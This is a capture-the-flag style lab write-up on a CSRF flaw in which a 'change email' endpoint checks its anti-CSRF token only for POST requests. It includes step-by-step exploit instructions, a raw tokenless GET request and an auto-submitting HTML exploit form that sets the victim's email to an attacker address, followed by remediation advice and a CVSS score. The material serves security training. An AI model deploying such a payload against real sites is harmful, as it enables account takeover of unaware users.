# Title: CSRF Where Token Validation Depends on Request Method

## Description
The application implements anti-CSRF tokens on the "change email" function, but the token is only validated when the request uses the `POST` method. If the same request is submitted using the `GET` method, the application processes it **without** verifying the CSRF token. This inconsistent enforcement reintroduces the CSRF vulnerability: an attacker can craft a `GET`-based exploit that omits the token entirely.

## Steps to Exploit
1. Log in and submit the email-change request, intercepting `POST /my-account/change-email` (which includes a valid `csrf` token).
2. Change the method to `GET` (e.g., using Burp's "Change request method") and remove the `csrf` parameter.
3. Confirm the server still accepts the request and updates the email.
4. Build a `GET`-based exploit (auto-submitting form or image/URL) hosted on the exploit server.
5. Deliver to a logged-in victim; their email changes without a valid token.

## Proof of Concept

**Working GET request without a token:**
```
GET /my-account/change-email?email=attacker@evil.com HTTP/1.1
Host: LAB-ID.web-security-academy.net
Cookie: session=VICTIM-SESSION
```

**Malicious exploit (hosted on attacker site):**
```html
<html>
  <body>
    <form action="https://<LAB-ID = 0a1f0046044a9fa3807c032500710038>.web-security-academy.net/my-account/change-email" method="GET">
      <input type="hidden" name="email" value="attacker@evil.com">
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```

The CSRF token is not required for `GET`, so the request succeeds using only the victim's cookies, changing the account email.

![6201](images/6201.png)
![6202](images/6202.png)
![6203](images/6203.png)
![6204](images/6204.png)
![6205](images/6205.png)
![6206](images/6206.png)

## Impact
- CSRF protection is effectively bypassed, enabling unauthorized email change and account takeover.
- Demonstrates a broken/inconsistent security control that may affect other endpoints.
- Loss of account integrity and confidentiality with no victim awareness.

## Mitigation / Remediation
1. Validate the anti-CSRF token for **all** HTTP methods that can perform state changes.
2. Reject state-changing operations over `GET`; restrict them to `POST`/`PUT`/`DELETE` with token validation.
3. Set session cookies to `SameSite=Lax` or `Strict`.
4. Require current-password confirmation for sensitive changes.

## CVSS Score
**CVSS v3.1 Score: 6.5 (Medium)**
**Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

### CVSS Justification
- **Attack Vector: Network** — Delivered via a malicious web page.
- **Attack Complexity: Low** — Switching to GET and dropping the token is trivial.
- **Privileges Required: None** — No account needed on the target.
- **User Interaction: Required** — Victim must visit the page while authenticated.
- **Scope: Unchanged** — Impact remains within the application.
- **Confidentiality Impact: None** — No direct disclosure by the request.
- **Integrity Impact: High** — Email change enables full account takeover.
- **Availability Impact: None** — No service disruption.
